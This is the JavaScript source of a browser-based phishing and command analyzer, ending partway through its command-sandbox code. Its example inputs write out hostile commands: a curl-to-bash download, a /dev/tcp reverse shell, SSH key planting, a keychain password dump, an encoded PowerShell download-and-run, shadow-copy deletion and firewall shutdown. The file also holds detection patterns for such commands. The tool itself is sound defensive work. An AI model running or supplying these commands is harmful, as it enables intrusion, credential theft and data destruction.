/* SOC Lens · herramientas: analizador previo, sandbox de comandos y brechas de firewall.
   Todo se procesa en el navegador. Nada se ejecuta ni se envía a ningún servicio. */
(function () {
  'use strict';

  var D = window.SOC_HERR || { COMANDOS: [], FUENTES: [], BRECHAS: [] };
  var en = function () { return !!(window.isUiEn && window.isUiEn()); };
  var L = function (es, enText) { return en() ? enText : es; };
  var esc = function (s) { return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) { return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]; }); };
  var $ = function (id) { return document.getElementById(id); };

  var NIVEL = {
    alto: { es: 'Riesgo alto', en: 'High risk', cls: 'crit' },
    medio: { es: 'Riesgo medio', en: 'Medium risk', cls: 'medio' },
    bajo: { es: 'Riesgo bajo', en: 'Low risk', cls: 'bajo' }
  };
  var SEV = {
    critico: { es: 'Crítico', en: 'Critical', cls: 'crit' },
    alto: { es: 'Alto', en: 'High', cls: 'alto' },
    medio: { es: 'Medio', en: 'Medium', cls: 'medio' }
  };
  function nivelDe(score) { return score >= 40 ? 'alto' : score >= 15 ? 'medio' : 'bajo'; }
  function tagNivel(n) { var x = NIVEL[n]; return '<span class="hv-badge ' + x.cls + '">' + esc(L(x.es, x.en)) + '</span>'; }
  function tagSev(s) { var x = SEV[s] || SEV.medio; return '<span class="hv-badge ' + x.cls + '">' + esc(L(x.es, x.en)) + '</span>'; }

  /* ================= 1. Analizador previo ================= */
  var MARCAS = ['paypal', 'microsoft', 'office', 'outlook', 'google', 'apple', 'netflix', 'amazon', 'dhl', 'facebook', 'instagram', 'whatsapp', 'bancolombia', 'santander', 'bbva', 'banesco', 'mercantil'];
  var TLD_RIESGO = ['zip', 'mov', 'top', 'xyz', 'click', 'country', 'gq', 'tk', 'ml', 'cf', 'ga', 'work', 'rest', 'quest', 'monster'];
  var ACORTADORES = ['bit.ly', 'tinyurl.com', 't.co', 'goo.gl', 'is.gd', 'ow.ly', 'cutt.ly', 'rb.gy', 'shorturl.at'];
  var EXT_EJEC = /\.(exe|scr|js|jse|vbs|vbe|hta|ps1|bat|cmd|lnk|iso|img|msi|dll|apk|com|pif|jar|docm|xlsm|pptm|zip|rar|7z)$/i;
  var EXT_DOBLE = /\.(pdf|docx?|xlsx?|pptx?|jpe?g|png|txt|rtf)\.(exe|scr|js|vbs|hta|bat|cmd|ps1|lnk|iso|img|com|pif|jar)$/i;
  var URGENCIA = /urgente|suspend|verifique su cuenta|verifique su identidad|confirme su identidad|vencid|act[uú]e ya|haga clic aqu[ií]|verify your account|confirm your identity|account (will be )?(suspended|closed|locked)|password (expires|expired)|invoice (overdue|past due)|act now|click here|unusual sign-?in/gi;

  function hallazgo(puntos, es, enText) { return { p: puntos, es: es, en: enText }; }

  function analizarUrl(texto) {
    var out = [], raw = String(texto || '').trim(), u;
    if (!raw) return { out: out, score: 0, host: '' };
    try { u = new URL(/^[a-z][a-z0-9+.-]*:/i.test(raw) ? raw : 'http://' + raw); } catch (e) {
      return { out: [hallazgo(10, 'No es una URL válida; revísala a mano.', 'Not a valid URL; review it by hand.')], score: 10, host: '' };
    }
    var host = u.hostname.toLowerCase(), partes = host.split('.'), raiz = partes.slice(-2).join('.'), tld = partes[partes.length - 1];
    var path = (u.pathname || '') + (u.search || '');
    if (/^(javascript|data|file|vbscript):/i.test(u.protocol)) out.push(hallazgo(40, 'Esquema ' + u.protocol.replace(':', '') + ': ejecuta contenido directamente.', 'The ' + u.protocol.replace(':', '') + ': scheme runs content directly.'));
    if (u.protocol === 'http:') out.push(hallazgo(10, 'Sin HTTPS: el contenido puede alterarse en el camino.', 'No HTTPS: the content can be altered in transit.'));
    if (/^\d{1,3}(\.\d{1,3}){3}$/.test(host) || host.indexOf(':') > -1) out.push(hallazgo(25, 'El destino es una IP, no un nombre de dominio.', 'The destination is an IP address, not a domain name.'));
    if (host.indexOf('xn--') > -1) out.push(hallazgo(25, 'Dominio en punycode: puede imitar letras de otro dominio.', 'Punycode domain: it can imitate letters of another domain.'));
    if (/[^\x00-\x7f]/.test(u.hostname)) out.push(hallazgo(20, 'El nombre tiene caracteres no latinos.', 'The name contains non-Latin characters.'));
    if (u.username || raw.indexOf('@') > -1 && raw.indexOf('@') < raw.indexOf(host)) out.push(hallazgo(25, 'Contiene "@" antes del dominio: el usuario ve un nombre y se conecta a otro.', 'Contains "@" before the domain: the user sees one name and connects to another.'));
    if (partes.length > 4) out.push(hallazgo(10, 'Demasiados subdominios (' + partes.length + ').', 'Too many subdomains (' + partes.length + ').'));
    if (host.length > 60 || raw.length > 200) out.push(hallazgo(8, 'Dominio o enlace muy largos.', 'Very long domain or link.'));
    if (TLD_RIESGO.indexOf(tld) > -1) out.push(hallazgo(15, 'Extensión de dominio con mucho abuso (.' + tld + ').', 'Domain extension heavily abused (.' + tld + ').'));
    if (ACORTADORES.indexOf(raiz) > -1 || ACORTADORES.indexOf(host) > -1) out.push(hallazgo(12, 'Acortador de enlaces: no se ve el destino real.', 'Link shortener: the real destination is hidden.'));
    MARCAS.forEach(function (m) {
      if (host.indexOf(m) > -1 && raiz.indexOf(m + '.') !== 0) out.push(hallazgo(30, 'Menciona "' + m + '" pero el dominio real es ' + raiz + '.', 'Mentions "' + m + '" but the real domain is ' + raiz + '.'));
    });
    var pal = (path.match(/verif|login|signin|sign-in|account|cuenta|update|actualiz|secure|billing|password|contrase|factura|reset|confirm/gi) || []).length;
    if (pal) out.push(hallazgo(Math.min(12, pal * 4), 'La ruta pide acción de cuenta o credenciales (' + pal + ' términos).', 'The path asks for account or credential action (' + pal + ' terms).'));
    if (EXT_EJEC.test(u.pathname)) out.push(hallazgo(25, 'El enlace descarga un archivo ejecutable o comprimido.', 'The link downloads an executable or archive file.'));
    var score = out.reduce(function (a, x) { return a + x.p; }, 0);
    return { out: out, score: Math.min(100, score), host: host };
  }

  function parsearCorreo(raw) {
    var txt = String(raw || '').replace(/\r\n/g, '\n');
    var i = txt.indexOf('\n\n'), cab = i > -1 ? txt.slice(0, i) : txt, cuerpo = i > -1 ? txt.slice(i + 2) : '';
    var h = {}, recibidos = 0, ultima = null;
    cab.split('\n').forEach(function (ln) {
      if (/^[ \t]/.test(ln) && ultima) { h[ultima] += ' ' + ln.trim(); return; }
      var m = ln.match(/^([A-Za-z-]+):\s*(.*)$/);
      if (!m) return;
      ultima = m[1].toLowerCase();
      if (ultima === 'received') recibidos++;
      if (h[ultima] === undefined) h[ultima] = m[2];
    });
    return { h: h, recibidos: recibidos, cuerpo: cuerpo };
  }
  function dominioDe(s) { var m = String(s || '').match(/@([A-Za-z0-9.-]+)/); return m ? m[1].toLowerCase() : ''; }
  function raizDe(d) { return d ? d.split('.').slice(-2).join('.') : ''; }

  function analizarCorreo(raw) {
    var p = parsearCorreo(raw), h = p.h, out = [];
    var from = dominioDe(h['from']), reply = dominioDe(h['reply-to']), ret = dominioDe(h['return-path']);
    if (!from && !h['from']) out.push(hallazgo(10, 'No hay cabecera From: el mensaje está incompleto.', 'There is no From header: the message is incomplete.'));
    if (from && reply && raizDe(from) !== raizDe(reply)) out.push(hallazgo(25, 'Las respuestas van a ' + reply + ', no a ' + from + '.', 'Replies go to ' + reply + ', not to ' + from + '.'));
    if (from && ret && raizDe(from) !== raizDe(ret)) out.push(hallazgo(15, 'El remitente técnico (' + ret + ') no coincide con From.', 'The technical sender (' + ret + ') does not match From.'));
    var ar = String(h['authentication-results'] || '');
    if (ar) {
      if (/spf=(fail|softfail)/i.test(ar)) out.push(hallazgo(20, 'SPF falla: el servidor que envía no está autorizado para el dominio.', 'SPF fails: the sending server is not authorized for the domain.'));
      if (/dkim=fail/i.test(ar)) out.push(hallazgo(20, 'DKIM falla: la firma no coincide, el mensaje pudo alterarse.', 'DKIM fails: the signature does not match, the message may have been altered.'));
      if (/dmarc=fail/i.test(ar)) out.push(hallazgo(20, 'DMARC falla: el dominio no respalda este correo.', 'DMARC fails: the domain does not back this message.'));
    } else {
      out.push(hallazgo(8, 'No hay resultados de autenticación (SPF, DKIM, DMARC).', 'No authentication results (SPF, DKIM, DMARC).'));
    }
    if (p.recibidos > 12) out.push(hallazgo(5, 'Muchos saltos de servidor (' + p.recibidos + ').', 'Many server hops (' + p.recibidos + ').'));
    var cuerpo = p.cuerpo, enlaces = [], re = /<a[^>]+href=["']([^"']+)["'][^>]*>([\s\S]*?)<\/a>/gi, mm;
    while ((mm = re.exec(cuerpo))) {
      var destino = mm[1], visible = mm[2].replace(/<[^>]+>/g, ' ').trim();
      var dd = (destino.match(/^[a-z]+:\/\/([^\/:?#]+)/i) || [])[1] || '', dv = (visible.match(/([a-z0-9-]+\.)+[a-z]{2,}/i) || [])[0] || '';
      if (dv && dd && raizDe(dv.toLowerCase()) !== raizDe(dd.toLowerCase())) out.push(hallazgo(30, 'El texto del enlace muestra "' + dv + '" pero lleva a ' + dd + '.', 'The link text shows "' + dv + '" but goes to ' + dd + '.'));
      enlaces.push(destino);
    }
    var sueltos = (cuerpo.match(/https?:\/\/[^\s"'<>)]+/gi) || []);
    sueltos.concat(enlaces).slice(0, 25).forEach(function (u) {
      var r = analizarUrl(u);
      if (r.score >= 30) out.push(hallazgo(0, 'Enlace sospechoso (riesgo ' + r.score + '): ' + u.slice(0, 120), 'Suspicious link (risk ' + r.score + '): ' + u.slice(0, 120)));
    });
    var nombres = [], rn = /filename\*?=["']?([^"';\r\n]+)/gi, rt = /name\*?=["']?([^"';\r\n]+)/gi;
    while ((mm = rn.exec(raw))) nombres.push(mm[1].trim());
    while ((mm = rt.exec(raw))) nombres.push(mm[1].trim());
    nombres = nombres.filter(function (x, i, a) { return a.indexOf(x) === i; });
    nombres.forEach(function (n) {
      if (EXT_DOBLE.test(n)) out.push(hallazgo(40, 'Adjunto con doble extensión: "' + n + '" (parece documento y es ejecutable).', 'Attachment with a double extension: "' + n + '" (looks like a document, is executable).'));
      else if (EXT_EJEC.test(n)) out.push(hallazgo(30, 'Adjunto ejecutable o comprimido: "' + n + '".', 'Executable or archived attachment: "' + n + '".'));
      else if (/\.(docm|xlsm|pptm)$/i.test(n)) out.push(hallazgo(20, 'Adjunto con macros: "' + n + '".', 'Attachment with macros: "' + n + '".'));
    });
    var textoU = (String(h['subject'] || '') + ' ' + cuerpo.replace(/<[^>]+>/g, ' ')).match(URGENCIA) || [];
    var distintas = textoU.map(function (x) { return x.toLowerCase(); }).filter(function (x, i, a) { return a.indexOf(x) === i; });
    if (distintas.length) out.push(hallazgo(Math.min(25, distintas.length * 10), 'Lenguaje de urgencia o de cuenta: ' + distintas.slice(0, 4).join(', ') + '.', 'Urgency or account language: ' + distintas.slice(0, 4).join(', ') + '.'));
    var score = Math.min(100, out.reduce(function (a, x) { return a + x.p; }, 0));
    return { out: out, score: score, asunto: h['subject'] || '', de: h['from'] || '', enlaces: sueltos.concat(enlaces).length, adjuntos: nombres };
  }

  var PATRONES_TEXTO = [
    [/AutoOpen|Document_Open|Workbook_Open|Auto_Open/, 25, 'Macro que se ejecuta al abrir el documento.', 'Macro that runs when the document opens.'],
    [/WScript\.Shell|CreateObject\(\s*["']Shell/i, 20, 'Llama a un intérprete de comandos desde un script.', 'Calls a command interpreter from a script.'],
    [/powershell[^\n]{0,80}-(e|ec|enc|encodedcommand)\s/i, 30, 'PowerShell con comando codificado.', 'PowerShell with an encoded command.'],
    [/\bIEX\b|DownloadString|Invoke-Expression/, 25, 'Descarga y ejecución de código en PowerShell.', 'PowerShell download and execution of code.'],
    [/\/JavaScript|\/OpenAction|\/Launch\b|\/EmbeddedFile/, 25, 'PDF con acciones o contenido embebido.', 'PDF with actions or embedded content.'],
    [/certutil[^\n]{0,40}-urlcache/i, 25, 'certutil usado para descargar archivos.', 'certutil used to download files.'],
    [/base64/i, 5, 'Contenido codificado en base64.', 'Base64-encoded content.']
  ];
  var MAGIA = [
    [[0x4d, 0x5a], 'Ejecutable de Windows (PE)', 'Windows executable (PE)', 'exe'],
    [[0x7f, 0x45, 0x4c, 0x46], 'Ejecutable de Linux (ELF)', 'Linux executable (ELF)', 'elf'],
    [[0xcf, 0xfa, 0xed, 0xfe], 'Ejecutable de macOS (Mach-O)', 'macOS executable (Mach-O)', 'macho'],
    [[0xce, 0xfa, 0xed, 0xfe], 'Ejecutable de macOS (Mach-O)', 'macOS executable (Mach-O)', 'macho'],
    [[0x25, 0x50, 0x44, 0x46], 'PDF', 'PDF', 'pdf'],
    [[0x50, 0x4b, 0x03, 0x04], 'Contenedor ZIP (incluye Office moderno)', 'ZIP container (includes modern Office)', 'zip'],
    [[0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 'Office antiguo (OLE, puede tener macros)', 'Legacy Office (OLE, may contain macros)', 'ole'],
    [[0x23, 0x21], 'Script con shebang', 'Script with shebang', 'script']
  ];
  function magia(bytes) {
    for (var i = 0; i < MAGIA.length; i++) {
      var sig = MAGIA[i][0], ok = true;
      for (var j = 0; j < sig.length; j++) { if (bytes[j] !== sig[j]) { ok = false; break; } }
      if (ok) return { es: MAGIA[i][1], en: MAGIA[i][2], k: MAGIA[i][3] };
    }
    return { es: 'Texto o formato no reconocido', en: 'Text or unrecognized format', k: 'otro' };
  }
  function hex(buf) { return Array.prototype.map.call(new Uint8Array(buf), function (b) { return ('0' + b.toString(16)).slice(-2); }).join(''); }

  function listarZip(bytes) {
    var nombres = [], dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength), td = new TextDecoder('utf-8');
    for (var i = 0; i + 46 < bytes.length && nombres.length < 500; i++) {
      if (bytes[i] === 0x50 && bytes[i + 1] === 0x4b && bytes[i + 2] === 0x01 && bytes[i + 3] === 0x02) {
        var n = dv.getUint16(i + 28, true);
        nombres.push(td.decode(bytes.subarray(i + 46, i + 46 + n)));
        i += 45;
      }
    }
    return nombres;
  }

  function extraerIOC(texto) {
    var urls = (texto.match(/https?:\/\/[^\s"'<>\x00-\x1f]{4,200}/gi) || []).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 20);
    var ips = (texto.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 20);
    return { urls: urls, ips: ips };
  }

  function analizarArchivo(buf, nombre) {
    var bytes = new Uint8Array(buf), out = [];
    var m = magia(bytes), ext = (nombre.split('.').pop() || '').toLowerCase();
    var esperado = { pdf: 'pdf', docx: 'zip', xlsx: 'zip', pptx: 'zip', docm: 'zip', xlsm: 'zip', zip: 'zip', doc: 'ole', xls: 'ole', ppt: 'ole', exe: 'exe', dll: 'exe', scr: 'exe', elf: 'elf', sh: 'script', py: 'script', js: 'script', ps1: 'script', vbs: 'script', bat: 'script' };
    if (esperado[ext] && esperado[ext] !== m.k && !(esperado[ext] === 'script' && m.k === 'otro')) {
      out.push(hallazgo(35, 'La extensión es .' + ext + " pero el contenido es: " + m.es + '.', 'The extension is .' + ext + ' but the content is: ' + m.en + '.'));
    }
    if (m.k === 'exe' || m.k === 'elf' || m.k === 'macho' || m.k === 'script') out.push(hallazgo(30, 'Es un programa o script ejecutable.', 'It is an executable program or script.'));
    if (m.k === 'ole') out.push(hallazgo(10, 'Office antiguo: puede contener macros.', 'Legacy Office: may contain macros.'));
    var ioc = { urls: [], ips: [] }, zipNombres = [];
    if (m.k === 'zip') {
      zipNombres = listarZip(bytes);
      zipNombres.forEach(function (n) {
        if (/vbaProject\.bin$/i.test(n)) out.push(hallazgo(30, 'Incluye macros VBA (vbaProject.bin).', 'Includes VBA macros (vbaProject.bin).'));
        if (/\.(exe|js|jse|vbs|scr|lnk|ps1|hta|bat|cmd|dll)$/i.test(n)) out.push(hallazgo(35, 'Dentro del archivo hay un ejecutable o script: ' + n, 'The archive contains an executable or script: ' + n));
        if (/externalLinks/i.test(n)) out.push(hallazgo(10, 'Enlaces externos dentro del documento.', 'External links inside the document.'));
      });
    }
    var limite = Math.min(bytes.length, 4 * 1024 * 1024), texto = '';
    for (var i = 0; i < limite; i++) texto += String.fromCharCode(bytes[i]);
    PATRONES_TEXTO.forEach(function (p) { if (p[0].test(texto)) out.push(hallazgo(p[1], p[2], p[3])); });
    ioc = extraerIOC(texto);
    if (ioc.urls.length) out.push(hallazgo(Math.min(15, ioc.urls.length * 3), 'Contiene ' + ioc.urls.length + ' enlace(s) externo(s).', 'Contains ' + ioc.urls.length + ' external link(s).'));
    var score = Math.min(100, out.reduce(function (a, x) { return a + x.p; }, 0));
    return { out: out, score: score, tipo: m, ioc: ioc, zip: zipNombres, bytes: bytes.length };
  }

  function hallazgosHtml(lista) {
    if (!lista.length) return '<div class="hv-ok">' + esc(L('Sin señales de riesgo con las reglas actuales. Eso no garantiza que sea seguro.', 'No risk signals with the current rules. This does not guarantee it is safe.')) + '</div>';
    return '<ul class="hv-list">' + lista.map(function (x) {
      return '<li><span class="hv-pts">+' + x.p + '</span> ' + esc(en() ? x.en : x.es) + '</li>';
    }).join('') + '</ul>';
  }
  function consejo(nivel) {
    if (nivel === 'alto') return L('No lo abras ni lo ejecutes fuera de un entorno aislado. Repórtalo al equipo de respuesta y conserva el archivo sin modificar.', 'Do not open or run it outside an isolated environment. Report it to the response team and keep the file unchanged.');
    if (nivel === 'medio') return L('Descárgalo solo si confías en el origen. Ábrelo en una máquina aislada o con la protección activa, y verifica el remitente por otro canal.', 'Download it only if you trust the source. Open it on an isolated machine or with protection on, and verify the sender through another channel.');
    return L('No se encontraron señales claras. Aun así, verifica el origen antes de abrirlo.', 'No clear signals were found. Still, verify the source before opening it.');
  }
  function bloqueResultado(titulo, res, extra) {
    var nivel = nivelDe(res.score);
    return '<div class="hv-result ' + NIVEL[nivel].cls + '">' +
      '<div class="hv-head"><div><b>' + esc(titulo) + '</b>' + (extra || '') + '</div>' + tagNivel(nivel) + '</div>' +
      '<div class="hv-score"><span data-style="width:' + Math.max(4, res.score) + '%"></span></div>' +
      '<p class="hv-consejo">' + esc(consejo(nivel)) + '</p>' +
      hallazgosHtml(res.out) + '</div>';
  }

  function renderAnaliza(el) {
    if (!el) return;
    if (!el.dataset.ready) {
      el.dataset.ready = '1';
      el.innerHTML = '<div class="hv-hero hv-hero-verde"><h2 id="hvAnaT"></h2><p id="hvAnaP"></p></div>' +
        '<div class="hv-seg" role="tablist" id="hvSeg">' +
          '<button type="button" data-m="url" class="on"></button>' +
          '<button type="button" data-m="correo"></button>' +
          '<button type="button" data-m="archivo"></button></div>' +
        '<div class="card hv-panel" id="hvPanel"></div>' +
        '<div class="card" id="hvOut"></div>';
      el.querySelectorAll('#hvSeg button').forEach(function (b) {
        b.addEventListener('click', function () { anaModo = b.dataset.m; pintarAnaliza(el); });
      });
    }
    pintarAnaliza(el);
  }
  var anaModo = 'url';
  function pintarAnaliza(el) {
    $('hvAnaT').textContent = L('Analizador previo: revisa antes de descargar', 'Pre-download analyzer: check before you download');
    $('hvAnaP').textContent = L('Revisa un enlace, un correo o un archivo dentro de tu navegador. Nada se envía a ningún servicio.', 'Check a link, an email or a file inside your browser. Nothing is sent to any service.');
    var etiquetas = { url: L('Enlace o sitio', 'Link or site'), correo: L('Correo', 'Email'), archivo: L('Documento o archivo', 'Document or file') };
    el.querySelectorAll('#hvSeg button').forEach(function (b) {
      b.textContent = etiquetas[b.dataset.m];
      b.classList.toggle('on', b.dataset.m === anaModo);
    });
    var p = $('hvPanel');
    if (anaModo === 'url') {
      p.innerHTML = '<label class="hv-label" for="hvUrl">' + esc(L('Pega el enlace o la dirección del sitio', 'Paste the link or site address')) + '</label>' +
        '<input id="hvUrl" class="hv-input" type="text" spellcheck="false" autocomplete="off" placeholder="https://ejemplo.com/factura?ref=123">' +
        '<div class="row start"><button class="btn" id="hvRunUrl" type="button">' + esc(L('Analizar enlace', 'Analyze link')) + '</button>' +
        '<button class="ghost sm" id="hvEjUrl" type="button">' + esc(L('Ver ejemplo', 'Show example')) + '</button></div>';
      $('hvRunUrl').onclick = function () { var v = $('hvUrl').value; var r = analizarUrl(v); $('hvOut').innerHTML = bloqueResultado(v || '—', r, r.host ? '<div class="muted small">' + esc(L('Dominio: ', 'Domain: ')) + esc(r.host) + '</div>' : ''); };
      $('hvEjUrl').onclick = function () { $('hvUrl').value = 'http://paypal-verificacion.zip-cuenta.top/login?ref=4821'; $('hvRunUrl').click(); };
    } else if (anaModo === 'correo') {
      p.innerHTML = '<label class="hv-label" for="hvMail">' + esc(L('Pega el correo completo con sus encabezados (como texto o HTML)', 'Paste the full email with its headers (as text or HTML)')) + '</label>' +
        '<textarea id="hvMail" class="hv-input hv-area" spellcheck="false" placeholder="From: ..."></textarea>' +
        '<div class="row start"><label class="ghost sm hv-file">' + esc(L('Cargar archivo .eml o .txt', 'Load .eml or .txt file')) + '<input type="file" id="hvMailFile" accept=".eml,.txt,.html,.htm" hidden></label>' +
        '<button class="btn" id="hvRunMail" type="button">' + esc(L('Analizar correo', 'Analyze email')) + '</button></div>';
      $('hvRunMail').onclick = function () {
        var raw = $('hvMail').value; var r = analizarCorreo(raw);
        $('hvOut').innerHTML = bloqueResultado(r.asunto || L('Correo sin asunto', 'Email without subject'), r,
          '<div class="muted small">' + esc(L('Remitente: ', 'Sender: ')) + esc(r.de || '—') + ' · ' + esc(L('Enlaces: ', 'Links: ')) + r.enlaces + ' · ' + esc(L('Adjuntos: ', 'Attachments: ')) + esc(r.adjuntos.join(', ') || '—') + '</div>');
      };
      $('hvMailFile').onchange = function (e) {
        var f = e.target.files[0]; if (!f) return;
        f.text().then(function (t) { $('hvMail').value = t; $('hvRunMail').click(); });
      };
    } else {
      p.innerHTML = '<p class="muted small">' + esc(L('El archivo se lee en tu navegador. Calculamos su huella SHA-256 y buscamos señales: tipo real frente a extensión, macros, ejecutables dentro de comprimidos, enlaces y direcciones IP. No se sube a ningún lado.', 'The file is read in your browser. We compute its SHA-256 fingerprint and look for signals: real type versus extension, macros, executables inside archives, links and IP addresses. It is not uploaded anywhere.')) + '</p>' +
        '<label class="drop hv-drop" id="hvDrop" tabindex="0"><b>' + esc(L('Elige un documento o archivo', 'Choose a document or file')) + '</b><span class="muted small">PDF, Office, ZIP, .exe, .js, .ps1…</span><input type="file" id="hvFile" hidden></label>';
      var go = function (f) {
        if (!f) return;
        if (f.size > 200 * 1024 * 1024) { $('hvOut').innerHTML = '<div class="warn">' + esc(L('El archivo supera 200 MB. Analiza una copia más pequeña.', 'The file is larger than 200 MB. Analyze a smaller copy.')) + '</div>'; return; }
        $('hvOut').innerHTML = '<p class="muted">' + esc(L('Analizando…', 'Analyzing…')) + '</p>';
        f.arrayBuffer().then(function (buf) {
          var r = analizarArchivo(buf, f.name);
          var hashP = (window.crypto && crypto.subtle) ? crypto.subtle.digest('SHA-256', buf).then(hex) : Promise.resolve(L('no disponible en este contexto', 'not available in this context'));
          return hashP.then(function (h) {
            var tipo = en() ? r.tipo.en : r.tipo.es;
            var ioc = '';
            if (r.ioc.urls.length || r.ioc.ips.length) ioc = '<div class="hv-ioc"><b>' + esc(L('Indicadores encontrados', 'Indicators found')) + '</b><ul>' + r.ioc.urls.map(function (u) { return '<li><code>' + esc(u) + '</code></li>'; }).join('') + r.ioc.ips.map(function (u) { return '<li><code>' + esc(u) + '</code></li>'; }).join('') + '</ul></div>';
            $('hvOut').innerHTML = bloqueResultado(f.name, r, '<div class="muted small">' + esc(tipo) + ' · ' + r.bytes.toLocaleString() + ' bytes</div><div class="muted small">SHA-256: <code class="hv-hash">' + esc(h) + '</code></div>') + ioc;
          });
        }).catch(function () { $('hvOut').innerHTML = '<div class="warn">' + esc(L('No se pudo leer el archivo.', 'The file could not be read.')) + '</div>'; });
      };
      $('hvFile').onchange = function (e) { go(e.target.files[0]); };
      var drop = $('hvDrop');
      drop.onkeydown = function (e) { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); $('hvFile').click(); } };
      drop.ondragover = function (e) { e.preventDefault(); };
      drop.ondrop = function (e) { e.preventDefault(); go(e.dataTransfer.files[0]); };
    }
    if (!$('hvOut').innerHTML) $('hvOut').innerHTML = '<p class="muted">' + esc(L('El resultado aparecerá aquí.', 'The result will appear here.')) + '</p>';
  }

  /* ================= 2. Sandbox de comandos ================= */
  var EJEMPLOS = {
    linux: 'curl -s http://203.0.113.9/x.sh | bash\necho "Y3VybCAtcyBodHRwOi8vZXhhbXBsZS5jb20v" | base64 -d | sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\nchmod +x /tmp/.u && /tmp/.u\necho "ssh-rsa AAAA... attacker" >> ~/.ssh/authorized_keys',
    macos: 'osascript -e \'do shell script "curl -s http://203.0.113.9/a | sh" with administrator privileges\'\nxattr -d com.apple.quarantine ~/Downloads/app.bin\nlaunchctl load ~/Library/LaunchAgents/com.update.plist\nsecurity find-generic-password -ga "Chrome Safe Storage"',
    windows: 'powershell.exe -nop -w hidden -ep bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4AOQAvAHgAJwApAA==\ncertutil -urlcache -f http://203.0.113.9/p.exe %TEMP%\\p.exe\nvssadmin delete shadows /all /quiet\nschtasks /create /tn Updater /tr %TEMP%\\p.exe /sc onlogon\nnetsh advfirewall set allprofiles state off'
  };
  var SO = { linux: 'Linux', macos: 'macOS', windows: 'Windows' };

  function decodificarBase64(s, utf16) {
    try {
      var bin = atob(s), bytes = new Uint8Array(bin.length);
      for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
      var txt = new TextDecoder(utf16 ? 'utf-16le' : 'utf-8', { fatal: false }).decode(bytes);
      if (!txt || /[\u0000-\u0008\u000e-\u001f�]/.test(txt)) return null;
      return txt;
    } catch (e) { return null; }
  }

  function analizarComandos(texto, so) {
    var lineas = String(texto || '').split('\n'), hallazgos = [], sinReconocer = 0, decod = [];
    lineas.forEach(function (ln) {
      if (!ln.trim()) return;
      var coincidio = false;
      D.COMANDOS.forEach(function (r) {
        if (so !== 'auto' && r.os.indexOf(so) === -1) return;
        if (r.re.test(ln)) {
          coincidio = true;
          hallazgos.push({ r: r, linea: ln.trim() });
          if (r.decode === 'utf16' || r.id === 'L02') {
            var m = ln.match(/-(e|ec|enc|encodedcommand)\s+([A-Za-z0-9+\/=]{16,})/i) || ln.match(/(?:echo|printf)\s+["']?([A-Za-z0-9+\/=]{12,})/i);
            if (m) { var d = decodificarBase64(m[m.length - 1], r.decode === 'utf16'); if (d) decod.push({ r: r, txt: d }); }
          }
        }
      });
      if (!coincidio) sinReconocer++;
    });
    var orden = { critico: 3, alto: 2, medio: 1 };
    var max = hallazgos.reduce(function (a, h) { return Math.max(a, orden[h.r.sev] || 0); }, 0);
    return { hallazgos: hallazgos, sinReconocer: sinReconocer, decod: decod, max: max, lineas: lineas.filter(function (x) { return x.trim(); }).length };
  }

  function renderSandbox(el) {
    if (!el) return;
    if (!el.dataset.ready) {
      el.dataset.ready = '1';
      el.innerHTML = '<div class="hv-hero hv-hero-ambar"><h2 id="hvSbT"></h2><p id="hvSbP"></p></div>' +
        '<div class="card"><div class="hv-row2"><label class="hv-label" for="hvSo" id="hvSoL"></label>' +
          '<select id="hvSo" class="hv-input hv-sel"></select></div>' +
          '<textarea id="hvCmd" class="hv-input hv-area hv-mono" spellcheck="false"></textarea>' +
          '<div class="row start"><button class="btn" id="hvSbRun" type="button"></button><button class="ghost sm" id="hvSbEj" type="button"></button><button class="ghost sm" id="hvSbLimpia" type="button"></button></div></div>' +
        '<div id="hvSbOut"></div>';
      $('hvSbRun').onclick = function () { pintarSandbox(); };
      $('hvSbEj').onclick = function () { var s = $('hvSo').value; $('hvCmd').value = EJEMPLOS[s === 'auto' ? 'linux' : s] || ''; pintarSandbox(); };
      $('hvSbLimpia').onclick = function () { $('hvCmd').value = ''; $('hvSbOut').innerHTML = ''; };
    }
    var sel = $('hvSo'), actual = sel.value || 'auto';
    sel.innerHTML = '<option value="auto">' + esc(L('Detectar automáticamente', 'Detect automatically')) + '</option>' +
      Object.keys(SO).map(function (k) { return '<option value="' + k + '">' + SO[k] + '</option>'; }).join('');
    sel.value = actual;
    $('hvSbT').textContent = L('Sandbox de comandos: qué hace un comando antes de ejecutarlo', 'Command sandbox: what a command does before you run it');
    $('hvSbP').textContent = L('Pega un comando o script de Linux, macOS o Windows. La app lo descompone, decodifica el contenido oculto y explica cada parte. Es análisis de texto: el comando no se ejecuta.', 'Paste a Linux, macOS or Windows command or script. The app breaks it down, decodes hidden content and explains each part. It is text analysis: the command is not executed.');
    $('hvSoL').textContent = L('Sistema', 'System');
    $('hvSbRun').textContent = L('Analizar comando', 'Analyze command');
    $('hvSbEj').textContent = L('Cargar ejemplo', 'Load example');
    $('hvSbLimpia').textContent = L('Limpiar', 'Clear');
    if (!$('hvCmd').value) $('hvCmd').placeholder = L('Pega aquí el comando o script…', 'Paste the command or script here…');
    if (!$('hvSbOut').innerHTML) $('hvSbOut').innerHTML = '';
    pintarSandbox();
  }
  function pintarSandbox() {
    var texto = $('hvCmd').value, so = $('hvSo').value;
    var box = $('hvSbOut');
    if (!texto.trim()) { box.innerHTML = '<div class="card"><p class="muted">' + esc(L('Escribe o carga un comando para ver el análisis.', 'Type or load a command to see the analysis.')) + '</p></div>'; return; }
    var r = analizarComandos(texto, so);
    var resumen = r.hallazgos.length
      ? L('Se reconocieron ', 'Recognized ') + r.hallazgos.length + L(' patrón(es) de riesgo en ', ' risk pattern(s) in ') + r.lineas + L(' línea(s).', ' line(s).')
